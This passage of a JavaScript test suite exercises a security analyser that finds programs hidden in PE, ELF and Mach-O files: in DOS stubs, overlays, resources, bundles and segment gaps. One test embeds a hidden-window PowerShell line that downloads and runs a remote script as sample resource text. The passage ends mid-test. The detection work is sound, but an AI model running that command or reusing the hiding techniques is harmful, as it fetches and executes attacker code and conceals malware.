  built.bytes.writeUInt32LE(built.bytes.readUInt32LE(sh + 16) + Math.ceil(PAYLOAD.length / 512) * 512, sh + 16);
  f = analyse(built.bytes);
  ov = members(f, 'overlay');
  assert.ok(ov.some(e => isPE(e) && /past the virtual size of section \.rsrc/.test(e.what)), plain(f.exeInfo.contents.listed).map(x => x.what).join('; '));
  // "PADDINGXX" in a section's slack is padding.
  built = P.pe({ rsrc: P.resources(tree), overlay: Buffer.from('PADDINGXX'.repeat(100)) });
  built.bytes.writeUInt32LE(built.bytes.readUInt32LE(sh + 16) + 1024, sh + 16);
  f = analyse(built.bytes);
  assert.equal(members(f).length, 0);
  assert.match(said(f), /past the virtual size of section \.rsrc \| padding \(the 9-byte pattern "PADDINGXX" repeated\)/);
});

// A DOS stub of `stub`'s bytes (padded to 512) between the DOS header and
// the PE header: everything after it moves, as a linker lays it out.
function withStub(bytes, stub) {
  const n = Math.ceil(stub.length / 512) * 512;
  const out = Buffer.concat([bytes.subarray(0, 0x40), stub, Buffer.alloc(n - stub.length), bytes.subarray(0x40)]);
  const lfa = 0x40 + n;
  out.writeUInt32LE(lfa, 0x3C);
  const opt = lfa + 24;
  out.writeUInt32LE(out.readUInt32LE(opt + 60) + n, opt + 60);
  const nsec = out.readUInt16LE(lfa + 6), sh = opt + out.readUInt16LE(lfa + 20);
  for (let i = 0; i < nsec; i++) out.writeUInt32LE(out.readUInt32LE(sh + 40 * i + 20) + n, sh + 40 * i + 20);
  return out;
}
const VBS = read('examples/windows-scripts/example.vbs');

test('a DOS stub over 1 KiB is listed; one of 1 KiB is the program\'s', () => {
  const tree = [{ type: 24, names: [{ name: 1, langs: [{ lang: 0, data: Buffer.from('<assembly/>') }] }] }];
  const base = P.pe({ rsrc: P.resources(tree) }).bytes;
  let f = analyse(withStub(base, PAYLOAD));
  const ov = members(f, 'overlay');
  assert.equal(ov.length, 1, plain(f.exeInfo.contents.listed));
  assert.equal(ov[0].offset, 0x40);
  assert.ok(isPE(ov[0]));
  assert.match(f.exeInfo.contents.listed[0].what, /in the DOS stub, between the DOS header and the PE header/);
  // Text in a stub of exactly 1 KiB: the program's own (no member, nothing said).
  f = analyse(withStub(base, Buffer.concat([VBS, Buffer.alloc(1024 - VBS.length, 0x20)])));
  assert.equal(members(f).length, 0, plain(f.exeInfo.contents.listed));
  assert.doesNotMatch(said(f), /DOS stub/);
});

test('header fields count only as far as the loader takes them: a bound import table, SizeOfHeaders', () => {
  const tree = [{ type: 24, names: [{ name: 1, langs: [{ lang: 0, data: Buffer.from('<assembly/>') }] }] }];
  const BOUND = 0x40 + 24 + 96 + 11 * 8;
  // A bound import table in the headers whose size runs over the gap
  // between two sections: it covers the header region only.
  let built = P.pe({ rsrc: P.resources(tree), gap: PAYLOAD });
  built.bytes.writeUInt32LE(0x1B0, BOUND);
  built.bytes.writeUInt32LE(0x7FFFFFFF, BOUND + 4);
  let f = analyse(built.bytes);
  let ov = members(f, 'overlay');
  assert.equal(ov.length, 1, plain(f.exeInfo.contents.listed));
  assert.ok(isPE(ov[0]));
  assert.match(f.exeInfo.contents.listed[0].what, /between sections/);
  // Inside the header region it covers its bytes: text there is the table's.
  built = P.pe({ rsrc: P.resources(tree) });
  VBS.copy(built.bytes, 0x1B0, 0, 0x50);
  built.bytes.writeUInt32LE(0x1B0, BOUND);
  built.bytes.writeUInt32LE(0x50, BOUND + 4);
  assert.equal(members(analyse(built.bytes)).length, 0);
  // SizeOfHeaders as large as the file, a resource at RVA 0 as large as
  // the file, and one that points at a program in .rsrc: the header
  // region ends where the first section's raw data starts, so the first
  // is no stretch of the file and the program is listed and analysed.
  const mk = (n) => P.pe({ rsrc: P.resources([{ type: 10, names: [
    { name: 'A', langs: [{ lang: 0x409, data: Buffer.alloc(0), rva: 0, size: n }] },
    { name: 'X', langs: [{ lang: 0x409, data: PAYLOAD }] }] }]) });
  const n = mk(1).bytes.length;
  for (const soh of [n, 0xFFFFFE00]) {
    const b = mk(n).bytes;
    b.writeUInt32LE(soh, 0x40 + 24 + 60);
    f = analyse(b);
    const r = members(f, 'resource');
    assert.deepEqual(plain(r.map(e => [e.path, e.skip || null])), [['[resource] RCDATA/X', null]], 'SizeOfHeaders ' + soh);
    assert.ok(isPE(r[0]));
    assert.match(said(f), /1 resource whose data is not one stretch of the file/);
  }
});

test('the program itself, as a resource, does not swallow the resources inside it', () => {
  // A resource over the headers (the program itself: listed, not
  // analysed), and one inside it that points at text in the DOS stub.
  const text = VBS.subarray(0, 512);
  const tree = (n) => P.resources([{ type: 10, names: [
    { name: 'A', langs: [{ lang: 0x409, data: Buffer.alloc(0), rva: 0, size: n }] },
    { name: 'T', langs: [{ lang: 0x409, data: Buffer.alloc(0), rva: 0x40, size: text.length }] }] }]);
  const b = withStub(P.pe({ rsrc: tree(0x400) }).bytes, text);
  assert.equal(b.readUInt32LE(0x40 + 0x200 + 24 + 60), 0x400);
  const f = analyse(b);
  const r = members(f, 'resource');
  assert.deepEqual(plain(r.map(e => [e.path, e.offset, e.size, e.skip || null])),
    [['[resource] RCDATA/A', 0, 0x400, 'depth'], ['[resource] RCDATA/T', 0x40, text.length, null]]);
  assert.match(f.exeInfo.contents.listed.find(x => /RCDATA\/T$/.test(x.path)).what, /^text$/);
});

// ELF fields of a 64-bit little-endian file.
const elfField = { shoff: 40, shentsize: 58, shnum: 60 };
test('an ELF: a program before the section header table, or under a grown section, is listed', () => {
  const elf = read('examples/elf/example');
  assert.equal(elf[4], 2);
  const shoff = Number(elf.readBigUInt64LE(elfField.shoff));
  // Inserted before the section header table, which moves after it.
  let b = Buffer.concat([elf.subarray(0, shoff), PAYLOAD, elf.subarray(shoff)]);
  b.writeBigUInt64LE(BigInt(shoff + PAYLOAD.length), elfField.shoff);
  let f = new ElfRenderer().analyzeForSecurity(ab(b), 'x');
  assert.ok((f._innerFiles || []).some(e => e.offset === shoff && isPE(e)), plain(f.exeInfo.contents.listed).map(x => x.path + ' ' + x.what).join('; '));
  // Appended, and the last section (by offset) grown over it.
  b = Buffer.concat([elf, PAYLOAD]);
  const shent = elf.readUInt16LE(elfField.shentsize), shnum = elf.readUInt16LE(elfField.shnum);
  let last = -1, lastOff = -1;
  for (let i = 0; i < shnum; i++) {
    const o = shoff + i * shent;
    if (b.readUInt32LE(o + 4) === 8) continue;
    const off = Number(b.readBigUInt64LE(o + 24));
    if (off > lastOff) { lastOff = off; last = o; }
  }
  b.writeBigUInt64LE(BigInt(b.length - lastOff), last + 32);
  f = new ElfRenderer().analyzeForSecurity(ab(b), 'x');
  assert.ok((f._innerFiles || []).some(e => e.offset === elf.length && isPE(e)), plain(f.exeInfo.contents.listed).map(x => x.path + ' ' + x.what).join('; '));
  assert.match(said(f), /not what a section of its kind holds/);
  // The file as built: nothing inside it is listed.
  f = new ElfRenderer().analyzeForSecurity(ab(elf), 'x');
  assert.equal((f._innerFiles || []).filter(e => e.source === 'overlay').length, 0);
});

// ── 10. Scripts in resources; structures checked past four bytes ─────────

test('text in a resource is a file from a small size; four bytes do not make a structure', () => {
  const ps = 'powershell -nop -w hidden -c "IEX (New-Object Net.WebClient).DownloadString(\'http://198.51.100.7/a.ps1\')"\r\n';
  const utf16 = Buffer.concat([Buffer.from([0xFF, 0xFE]), Buffer.from(ps.repeat(4), 'utf16le')]);
  const crim = Buffer.concat([Buffer.from('CRIM'), rnd(20000, 3)]);
  const msft = Buffer.concat([Buffer.from('MSFT'), rnd(20000, 4)]);
  const realCrim = Buffer.alloc(64);
  realCrim.write('CRIM', 0, 'latin1'); realCrim.writeUInt32LE(64, 4); realCrim.writeUInt16LE(3, 8); realCrim.writeUInt16LE(1, 10);
  const f = analyse(P.pe({ rsrc: P.resources([
    { type: 10, names: [
      { name: 'U16', langs: [{ lang: 0, data: utf16 }] },
      { name: 'ASCII', langs: [{ lang: 0, data: Buffer.from(ps) }] },
      { name: 'TINY', langs: [{ lang: 0, data: Buffer.from('v1.2.3') }] },
      { name: 'CRIM', langs: [{ lang: 0, data: crim }] },
      { name: 'MSFT', langs: [{ lang: 0, data: msft }] },
      { name: 'WEVT', langs: [{ lang: 0, data: realCrim }] },
    ] },
    { type: 24, names: [{ name: 1, langs: [{ lang: 0, data: Buffer.from('cmd /c ' + ps) }] }] },
  ]) }).bytes);
  const by = new Map(f.exeInfo.contents.listed.map(x => [x.path, x.what]));
  assert.equal(by.get('[resource] RCDATA/U16'), 'text (UTF-16)');
  assert.equal(by.get('[resource] RCDATA/ASCII'), 'text');
  assert.equal(by.get('[resource] MANIFEST/1'), 'text');
  assert.match(by.get('[resource] RCDATA/CRIM'), /^data/);
  assert.match(by.get('[resource] RCDATA/MSFT'), /^data/);
  assert.ok(!by.has('[resource] RCDATA/TINY'));
  assert.ok(!by.has('[resource] RCDATA/WEVT'));
  assert.match(said(f), /resource RCDATA\/WEVT \| event manifest \(WEVT_TEMPLATE\): a structure Windows reads/);
  // Text under the floor is said to be text under the floor.
  assert.match(said(f), /1 smaller resource that reads as text \| under the 64 bytes from which text is listed/);
  assert.doesNotMatch(said(f), /smaller resource with no file's magic/);
});

test('ASCII or UTF-8 text in a type the loader or the UI reads is listed; its UTF-16 strings and an XML manifest are not', () => {
  const vbs = read('examples/windows-scripts/example.vbs');
  const f = analyse(P.pe({ rsrc: P.resources([
    { type: 16, names: [{ name: 1, langs: [{ lang: 0, data: vbs }] }] },
    { type: 3, names: [{ name: 2, langs: [{ lang: 0, data: Buffer.concat([Buffer.from([0xEF, 0xBB, 0xBF]), vbs]) }] }] },
    { type: 6, names: [{ name: 3, langs: [{ lang: 0, data: Buffer.from(vbs.toString('latin1'), 'utf16le') }] }] },
    { type: 24, names: [{ name: 1, langs: [{ lang: 0, data: Buffer.from('<?xml version="1.0"?><assembly>' + ' '.repeat(200) + '</assembly>') }] }] },
  ]) }).bytes);
  const by = new Map(f.exeInfo.contents.listed.map(x => [x.path, x]));
  assert.equal(by.get('[resource] VERSION/1').what, 'text');
  assert.equal(by.get('[resource] VERSION/1').offset, members(f, 'resource').find(e => e.path === '[resource] VERSION/1').offset);
  assert.equal(by.get('[resource] ICON/2').what, 'text');
  assert.ok(!by.has('[resource] STRING/3'));
  assert.ok(!by.has('[resource] MANIFEST/1'));
  assert.match(said(f), /1 STRING resource \| a type the loader or the user interface reads: not listed unless it holds a recognised file or ASCII or UTF-8 text/);
});

// ── 11. A payload at the head of a large overlay ─────────────────────────

test('an overlay over 32 MiB: trailing padding is cut off, a program at its head is cut out', () => {
  const MiB = 1024 * 1024;
  let f = analyse(P.pe(Object.assign({}, MANIFEST, { overlay: Buffer.concat([PAYLOAD, Buffer.alloc(33 * MiB)]) })).bytes);
  let ov = members(f, 'overlay');
  assert.equal(ov.length, 1);
  assert.equal(ov[0].size, PAYLOAD.length);
  assert.match(said(f), /padding \(byte 0x0 repeated\)/);
  // Random bytes after it: the program is cut out; the rest is too large,
  // and the analysis says so.
  f = analyse(P.pe(Object.assign({}, MANIFEST, { overlay: Buffer.concat([PAYLOAD, rnd(33 * MiB, 5)]) })).bytes);
  ov = members(f, 'overlay');
  assert.equal(ov.length, 2);
  assert.equal(ov[0].size, PAYLOAD.length);
  assert.ok(isPE(ov[0]));
  assert.equal(ov[1].size, 33 * MiB);
  assert.ok(f.incomplete.some(x => /too large to analyse/.test(x.what) && x.severity === 'info'));
  assert.ok(Verdict.compute(f).incomplete.length > 0, 'not "nothing found"');
});

// ── 13. Names ────────────────────────────────────────────────────────────

test('names that clean to one path are numbered, not called languages; a name does not pick the analyser', () => {
  const f = analyse(P.pe({ rsrc: P.resources([{ type: 10, names: [
    { name: 'a/b', langs: [{ lang: 0x409, data: rnd(17000, 1) }] },
    { name: 'a_b', langs: [{ lang: 0x409, data: rnd(17000, 2) }] },
    { name: 'a\\b', langs: [{ lang: 0x409, data: rnd(17000, 3) }, { lang: 0x407, data: rnd(17000, 4) }] },
    { name: 'x.exe', langs: [{ lang: 0, data: rnd(17000, 5) }] },
  ] }]) }).bytes);
  const ps = members(f, 'resource').map(e => e.path).sort();
  assert.deepEqual(plain(ps), ['[resource] RCDATA/a_b', '[resource] RCDATA/a_b (2)', '[resource] RCDATA/a_b (3)', '[resource] RCDATA/a_b (language 0407)', '[resource] RCDATA/x.exe']);
  const x = members(f, 'resource').find(e => e.path.endsWith('x.exe'));
  assert.equal(x.name, 'x_exe');
});

test('a directory of exactly 512 leaves was read whole', () => {
  const names = [];
  for (let i = 0; i < 512; i++) names.push({ name: i + 1, langs: [{ lang: 0, data: Buffer.from([i & 0xFF, 1, 2, 3]) }] });
  let f = analyse(P.pe({ rsrc: P.resources([{ type: 2, names: names.slice(0, 256) }, { type: 3, names: names.slice(256) }]) }).bytes);
  assert.deepEqual(plain(f.exeInfo.contents.limits), []);
  f = analyse(P.pe({ rsrc: P.resources([{ type: 2, names: names.slice(0, 256) }, { type: 3, names: names.slice(256) }, { type: 4, names: [{ name: 1, langs: [{ lang: 0, data: Buffer.from('more') }] }] }]) }).bytes);
  assert.match(f.exeInfo.contents.limits.join(' '), /the first 512 resources were read/);
});

// ── Claims and views that would hide bytes ──────────────────────────────

// A .NET bundle appended to `built`: the marker, then `lead` bytes, then
// the manifest listing `files` ({ path, at, size }, offsets in the file).
function bundleOver(built, lead, files) {
  const SIG = Buffer.from('8b1202b96a612038727b930214d7a03213f5b9e6efae3318ee3b2dce24b36aae', 'hex');
  const str7 = (s) => Buffer.concat([Buffer.from([Buffer.byteLength(s)]), Buffer.from(s)]);
  const marker = Buffer.alloc(40);
  SIG.copy(marker, 8);
  const pre = Buffer.concat([built, marker, lead]);
  const tail = (list) => {
    const head = Buffer.alloc(12);
    head.writeUInt32LE(1, 0);
    head.writeInt32LE(list.length, 8);
    return Buffer.concat([head, str7('bundle-id'), ...list.map((f) => {
      const e = Buffer.alloc(17);
      e.writeUInt32LE(f.at, 0);
      e.writeUInt32LE(f.size, 8);
      e[16] = 1;
      return Buffer.concat([e, str7(f.path)]);
    })]);
  };
  const total = pre.length + tail(files.map(f => Object.assign({}, f, { size: 0 }))).length;
  const out = Buffer.concat([pre, tail(files.map(f => Object.assign({}, f, { size: f.size === 'all' ? total - f.at : f.size })))]);
  out.writeUInt32LE(pre.length, built.length);
  return out;
}

test('a .NET bundle file that is the whole program, or runs past the file, claims nothing', () => {
  const built = P.pe({ rsrc: P.resources([{ type: 10, names: [{ name: 7, langs: [{ lang: 0, data: PAYLOAD }] }] }]) }).bytes;
  // One file from byte 0 to the end: the scan skips it as a copy of the
  // program, so the program's resource and overlay are listed anyway.
  let f = analyse(bundleOver(built, PAYLOAD, [{ path: 'a', at: 0, size: 'all' }]));
  assert.ok(f.peInfo.dotnetHost && f.peInfo.dotnetHost.bundle, 'read as a bundle');
  assert.ok(members(f, 'resource').some(isPE), 'the resource program');
  assert.ok(members(f, 'overlay').some(e => isPE(e) && e.offset === built.length + 40), 'the appended program');
  // A file inside the program's image is not where a bundle's loader reads.
  f = analyse(bundleOver(built, PAYLOAD, [{ path: 'a', at: 0x200, size: 'all' }]));
  assert.ok(members(f, 'overlay').some(e => isPE(e) && e.offset === built.length + 40));
  // A file that runs past the file is not read: the bytes it would cover are.
  f = analyse(bundleOver(built, PAYLOAD, [{ path: 'a', at: built.length + 40, size: 1 << 20 }]));
  assert.ok(members(f, 'overlay').some(e => isPE(e) && e.offset === built.length + 40));
});

test('PyInstaller: an option, dependency or symlink entry holds no data the reader reads', () => {
  for (const type of ['o', 'd', 'n']) {
    const arc = Buffer.from(B.carchive([
      { name: 'pyi-option', type, data: PAYLOAD },
      { name: 'a.txt', type: 'x', data: B.utf8('hello there, a bundled file') },
    ]));
    const f = analyse(P.pe(Object.assign({}, MANIFEST, { overlay: arc })).bytes);
    assert.equal(f.pythonInfo.packer, 'PyInstaller', type);
    const ov = members(f, 'overlay');
    assert.equal(ov.length, 1, type);
    assert.ok(isPE(ov[0]), type);
  }
});

test('an appended ZIP\'s comment is no part of what ZIP readers read', () => {
  const z = zip([{ name: 'readme.txt', data: Buffer.from('read me first, please') }]);
  // The end record's comment length covers a program after it.
  z.writeUInt16LE(PAYLOAD.length, z.length - 2);
  const built = P.pe(Object.assign({}, MANIFEST, { overlay: Buffer.concat([z, PAYLOAD]) }));
  const r = RenderRoute._readZip({}, ab(built.bytes), { id: 'pe', via: 'magic' });
  assert.ok(r && r.claims, 'the ZIP is read');
  const f = analyse(built.bytes, { claims: r.claims });
  const ov = members(f, 'overlay');
  assert.equal(ov.length, 1);
  assert.equal(ov[0].offset, built.overlayAt + z.length);
  assert.ok(isPE(ov[0]));
});

test('an appended ZIP: bytes between the directory\'s last record and the end record are listed', () => {
  // The archive's offsets are the file's (as a tool appending to a
  // program writes them): readers find its directory where it is.
  const base = P.pe(Object.assign({}, MANIFEST, { overlay: Buffer.alloc(1) })).overlayAt;
  const z = zip([{ name: 'readme.txt', data: Buffer.from('read me first, please') }]);
  const at = z.length - 22;
  const cdSize = z.readUInt32LE(at + 12), cdOff = z.readUInt32LE(at + 16) + base;
  z.writeUInt32LE(z.readUInt32LE(at - cdSize + 42) + base, at - cdSize + 42);
  z.writeUInt32LE(cdOff, at + 16);
  const run = (overlay) => {
    const built = P.pe(Object.assign({}, MANIFEST, { overlay }));
    assert.equal(built.overlayAt, base);
    const r = RenderRoute._readZip({}, ab(built.bytes), { id: 'pe', via: 'magic' });
    assert.ok(r && r.claims && r.members.length, 'the ZIP is read');
    return members(analyse(built.bytes, { claims: r.claims }), 'overlay');
  };
  // A program after the directory, before the end record.
  let ov = run(Buffer.concat([z.subarray(0, at), PAYLOAD, z.subarray(at)]));
  assert.equal(ov.length, 1);
  assert.equal(ov[0].offset, base + at);
  assert.equal(ov[0].size, PAYLOAD.length);
  assert.ok(isPE(ov[0]));
  assert.equal(run(z).length, 0);
  // A Zip64 archive: its end record and locator are read, nothing listed;
  // a program between the directory and the Zip64 end record is.
  const z64 = (between) => {
    const rec = Buffer.alloc(56);
    rec.writeUInt32LE(0x06064b50, 0); rec.writeBigUInt64LE(44n, 4); rec.writeUInt16LE(45, 12); rec.writeUInt16LE(45, 14);
    rec.writeBigUInt64LE(1n, 24); rec.writeBigUInt64LE(1n, 32); rec.writeBigUInt64LE(BigInt(cdSize), 40); rec.writeBigUInt64LE(BigInt(cdOff), 48);
    const loc = Buffer.alloc(20);
    loc.writeUInt32LE(0x07064b50, 0); loc.writeBigUInt64LE(BigInt(base + at + between.length), 8); loc.writeUInt32LE(1, 16);
    const end = Buffer.from(z.subarray(at));
    end.writeUInt16LE(0xFFFF, 8); end.writeUInt16LE(0xFFFF, 10); end.writeUInt32LE(0xFFFFFFFF, 12); end.writeUInt32LE(0xFFFFFFFF, 16);
    return Buffer.concat([z.subarray(0, at), between, rec, loc, end]);
  };
  assert.equal(run(z64(Buffer.alloc(0))).length, 0);
  ov = run(z64(PAYLOAD));
  assert.equal(ov.length, 1);
  assert.equal(ov[0].offset, base + at);
  assert.ok(isPE(ov[0]));
});

test('a leaf inside a structure that is not listed is listed itself', () => {
  // An icon whose bytes hold a program after 64 bytes; an RCDATA leaf
  // points at the program. The icon is not a file; the program is.
  const icon = Buffer.concat([Buffer.alloc(64, 0x11), PAYLOAD]);
  const tree = [{ type: 3, names: [{ name: 1, langs: [{ lang: 0, data: icon }] }] }, { type: 10, names: [{ name: 2, langs: [{ lang: 0, data: Buffer.alloc(0), at: 0, size: PAYLOAD.length }] }] }];
  const built = P.pe({ rsrcRaw: (rva) => {
    const b = P.resources(tree)(rva);
    const ents = entries(b);
    b.writeUInt32LE(b.readUInt32LE(ents[0]) + 64, ents[1]);
    return b;
  } });
  const f = analyse(built.bytes);
  const r = members(f, 'resource');
  assert.equal(r.length, 1);
  assert.equal(r[0].path, '[resource] RCDATA/2');
  assert.ok(isPE(r[0]));
  assert.match(said(f), /1 ICON resource \| a type the loader or the user interface reads: not listed unless/);
});

test('Mach-O: bytes between segments, and after a code signature its load command stretches over, are listed', () => {
  // A gap: the second segment moved on by the program's size.
  const go = read('examples/macos-system/go-buildinfo');
  const pad = Math.ceil(PAYLOAD.length / 4096) * 4096;
  const seg = (b, name) => {
    for (let i = 0, off = 32; i < b.readUInt32LE(16); i++, off += b.readUInt32LE(off + 4)) {
      if (b.readUInt32LE(off) === 0x19 && b.toString('latin1', off + 8, off + 24).replace(/\0+$/, '') === name) return off;
    }
    return -1;
  };
  const dataAt = Number(go.readBigUInt64LE(seg(go, '__DATA') + 40));
  let b = Buffer.concat([go.subarray(0, dataAt), PAYLOAD, Buffer.alloc(pad - PAYLOAD.length), go.subarray(dataAt)]);
  b.writeBigUInt64LE(BigInt(dataAt + pad), seg(b, '__DATA') + 40);
  let f = new MachoRenderer().analyzeForSecurity(ab(b), 'x');
  let m = (f._innerFiles || []).filter(e => e.source === 'overlay');
  assert.ok(m.some(e => e.offset === dataAt && isPE(e)), plain(f.exeInfo.contents.listed).map(x => x.path + ' ' + x.what).join('; '));
  // The signature's load command grown over an appended program.
  const dy = read('examples/macos-system/example.dylib');
  b = Buffer.concat([dy, PAYLOAD]);
  for (let i = 0, off = 32; i < b.readUInt32LE(16); i++, off += b.readUInt32LE(off + 4)) {
    if (b.readUInt32LE(off) === 0x1D) b.writeUInt32LE(b.readUInt32LE(off + 12) + PAYLOAD.length, off + 12);
  }
  f = new MachoRenderer().analyzeForSecurity(ab(b), 'x');
  m = (f._innerFiles || []).filter(e => e.source === 'overlay');
  assert.ok(m.some(e => e.offset === dy.length && isPE(e)), plain(f.exeInfo.contents.listed).map(x => x.path + ' ' + x.what).join('; '));
  // The files as built: nothing inside them is listed.
  for (const x of [go, dy]) {
    f = new MachoRenderer().analyzeForSecurity(ab(x), 'x');
    assert.equal((f._innerFiles || []).filter(e => e.source === 'overlay').length, 0);
  }
});

// ── What the new walks cost on hostile shapes ───────────────────────────

const bare = () => ({ externalRefs: [], interestingStrings: [], metadata: {} });
const timed = (fn) => { const t0 = Date.now(); const r = fn(); return { r, ms: Date.now() - t0 }; };

test('hostile shapes stay bounded: 65,535 sections with gaps, 50,000 claims with gaps, 256 string tables over one range', () => {
  // 65,535 sections of 16 bytes, 16 bytes of noise between each.
  const n = 65535;
  const table = 0x40 + 24 + 0xE0 + 40 * n;
  const bytes = new Uint8Array(rnd(table + n * 32, 21));
  bytes.set([0x40, 0, 0, 0], 0x3C);
  const sections = [];
  for (let i = 0; i < n; i++) sections.push({ name: '.s', virtualSize: 16, virtualAddress: 0x1000 + i * 0x1000, rawDataSize: 16, rawDataOffset: table + i * 32 });
  const pe = { coff: { optHeaderSize: 0xE0, numSections: n }, optional: { fileAlignment: 1, sizeOfHeaders: 1024 }, sections, dataDirectories: [] };
  let f = bare();
  let t = timed(() => ExeContents.apply(f, bytes, { format: 'pe', pe, overlay: null, claims: [], budget: null }));
  assert.ok(t.ms < 10000, 'sections: ' + t.ms + ' ms');
  // Small pieces of one kind: the 64 largest listed, the rest counted.
  assert.equal(f.exeInfo.contents.listed.filter(x => /^data, entropy/.test(x.what)).length, 64);
  assert.match(said(f), /\d[\d,]* more pieces of data under 16,384 bytes \| not listed: the 64 largest of their kind are/);
  // 50,000 claimed ranges with 20 bytes between each, past the image.
  const ov = new Uint8Array(rnd(50000 * 40, 22));
  const claims = [];
  for (let i = 0; i < 50000; i++) claims.push({ start: i * 40, end: i * 40 + 20, by: 'zip', label: 'a ZIP archive', path: '[z]' });
  f = bare();
  t = timed(() => ExeContents.apply(f, ov, { format: 'macho', overlay: [1, ov.length], claims, budget: null }));
  assert.ok(t.ms < 10000, 'claims: ' + t.ms + ' ms');
  assert.ok(f.exeInfo.contents.notListed.length < 20, 'said once per kind, counted');
  // 256 string tables over the same 16 MiB of text.
  const text = new Uint8Array(16 * 1024 * 1024).fill(0x61);
  const elf = { ehsize: 64, phoff: 64, phnum: 0, phentsize: 56, shoff: 0, shnum: 0, shentsize: 64, segments: [], sections: [] };
  for (let i = 0; i < 256; i++) elf.sections.push({ name: '.strtab', type: 3, flags: 0, offset: 4096, size: text.length - 8192 });
  f = bare();
  t = timed(() => ExeContents.apply(f, text, { format: 'elf', elf, overlay: null, claims: [], budget: null }));
  assert.ok(t.ms < 10000, 'string tables: ' + t.ms + ' ms');
});

test('hostile shapes stay bounded: 64 MiB of zeros then one byte; a symbol table of two million records', () => {
  const MiB = 1024 * 1024;
  const big = new Uint8Array(64 * MiB + 1);
  big[big.length - 1] = 1;
  let f = bare();
  let t = timed(() => ExeContents.apply(f, big, { format: 'macho', overlay: [1, big.length], claims: [], budget: null }));
  assert.ok(t.ms < 10000, 'padding: ' + t.ms + ' ms');
  assert.equal(members(f).length, 0);
  // Two million all-zero records (class 0, section 0): read through, cut.
  const sym = new Uint8Array(2000000 * 18 + 8);
  sym[2000000 * 18] = 4;
  const pe = { coff: { symbolTable: 4, symbolCount: 2000000 - 1, numSections: 1, optHeaderSize: 0xE0 }, sections: [], dataDirectories: [] };
  t = timed(() => ExeContents.coffSymbols(sym, pe));
  assert.ok(t.ms < 5000, 'symbols: ' + t.ms + ' ms');
});

// The data entries of a directory built by P.resources.
function entries(b) {
  const out = [];
  const walk = (o, level) => {
    const n = b.readUInt16LE(o + 12) + b.readUInt16LE(o + 14);
    for (let i = 0; i < n; i++) {
      const d = b.readUInt32LE(o + 20 + 8 * i);
      if (d & 0x80000000) { if (level < 2) walk(d & 0x7FFFFFFF, level + 1); } else out.push(d);
    }
  };
  walk(0, 0);
  return out;
}

void L;

test('hostile shapes stay bounded: load commands whose counts and offsets lie, a SuperBlob that names itself', () => {
  // Commands the walk saw, as the Mach-O parser leaves them.
  const b = Buffer.alloc(0x2000, 0x41);
  b.writeUInt32LE(0xFEEDFACF, 0);
  const cmds = [];
  let at = 32;
  const cmd = (kind, size, fill) => { b.writeUInt32LE(kind, at); b.writeUInt32LE(size, at + 4); if (fill) fill(at); cmds.push({ cmd: kind, cmdsize: size, offset: at }); at += size; };
  cmd(0x32, 32, (p) => b.writeUInt32LE(0xFFFFFFFF, p + 20));          // LC_BUILD_VERSION, ntools past it
  cmd(0x0C, 64, (p) => b.writeUInt32LE(0xFFFFFFF0, p + 8));           // LC_LOAD_DYLIB, name past it
  cmd(0x0C, 64, (p) => b.writeUInt32LE(24, p + 8));                   // a name without its NUL
  cmd(0x19, 96, null);                                                // LC_SEGMENT_64 claiming 2^32 sections
  cmds[cmds.length - 1].segment = { nsects: 0xFFFFFFFF };
  const inCmds = at;
  cmd(0x1B, 0x400, null);                                             // LC_UUID past sizeofcmds
  const sizeofcmds = inCmds + 64 - 32;
  const t0 = Date.now();
  const gaps = ExeContents.machoGaps(b, { baseOffset: 0, magic: 0xFEEDFACF, sizeofcmds, loadCommands: cmds, segments: [] }, b.length);
  assert.ok(Date.now() - t0 < 5000);
  // Each command covers what its kind holds and never past sizeofcmds:
  // the build version and the segment their cmdsize, the library whose
  // name lies past it its 24 fixed bytes, the name without a NUL to the
  // command's end, the stretched LC_UUID its 24 bytes.
  assert.deepEqual(plain(gaps.map(g => [g[0], g[1]])), [[32 + 32 + 24, 32 + 32 + 64], [inCmds + 24, b.length]]);
  // A SuperBlob whose 4 billion entries all name itself: 10 read.
  const c = Buffer.alloc(0x400);
  c.writeUInt32BE(0xFADE0CC0, 0); c.writeUInt32BE(c.length, 4); c.writeUInt32BE(0xFFFFFFFF, 8);
  for (let i = 0; i < 100; i++) { c.writeUInt32BE(0xFADE0C02, 12 + 8 * i); c.writeUInt32BE(0, 16 + 8 * i); }
  const m = Buffer.concat([Buffer.from(b.subarray(0, 0x1000)), c]);
  const g2 = ExeContents.machoGaps(m, { baseOffset: 0, magic: 0xFEEDFACF, sizeofcmds, loadCommands: cmds, segments: [], codeSignature: { dataoff: 0x1000, datasize: 0xFFFFFFFF } }, m.length);
  assert.ok(g2.some(([gs, ge]) => gs === 0x1000 + 12 + 80 && ge === m.length), JSON.stringify(g2));
});

test('hostile shapes stay bounded: 4,100 certificate entries whose headers do not read; a py2exe zip that does not inflate', () => {
  // The first entry's header reads (a table it is), the rest do not.
  const parts = [P.winCert(Buffer.alloc(8, 0x2A))];
  for (let i = 0; i < 4099; i++) { const e = Buffer.alloc(16, 0x2A); e.writeUInt32LE(16, 0); e.writeUInt32LE(0, 4); parts.push(e); }
  const table = Buffer.concat(parts);
  const bytes = Buffer.concat([Buffer.alloc(0x400), table]);
  const t0 = Date.now();
  const dirs = [];
  dirs[4] = { rva: 0x400, size: table.length };
  const s = ExeContents.signature(bytes, { dataDirectories: dirs });
  // A bound against a hang, not a timing: one look at each entry's head.
  assert.ok(Date.now() - t0 < 10000);
  assert.equal(s.capped, 4096);
  // The rest of the table is read from the first 4 places in doubt and
  // from the place the walk stops at; the other 4,091 are counted.
  assert.equal(s.raw.length, 5);
  assert.equal(s.doubtCapped, 4096 - 1 - 4);
  assert.equal(s.headers.length, 4097);
  // Its readings overlap: 40 places in doubt in front of 8 MiB of one
  // byte are 5 pieces that share their end, its run found once.
  const doubts = [P.winCert(Buffer.alloc(8, 0x2A))];
  for (let i = 0; i < 40; i++) { const e = Buffer.alloc(16, 0x2A); e.writeUInt32LE(16, 0); doubts.push(e); }
  const t1 = Date.now();
  const big = analyse(P.pe(Object.assign({}, MANIFEST, { cert: Buffer.concat(doubts.concat([Buffer.alloc(8 * 1024 * 1024, 0x2A)])) })).bytes);
  assert.ok(Date.now() - t1 < 10000);
  assert.match(big.exeInfo.contents.limits.join(' | '), /more than 4 places in the certificate table where no entry's header reads/);
  // A py2exe program whose scripts import 10,000 names, with a deflated
  // entry under each tried name that does not inflate: no module, no hang.
  const imports = [];
  for (let i = 0; i < 10000; i++) imports.push('m' + i + '.sub.deeper');
  let tried = 0;
  const z = { appended: {}, appendedHead: () => { tried++; return null; } };
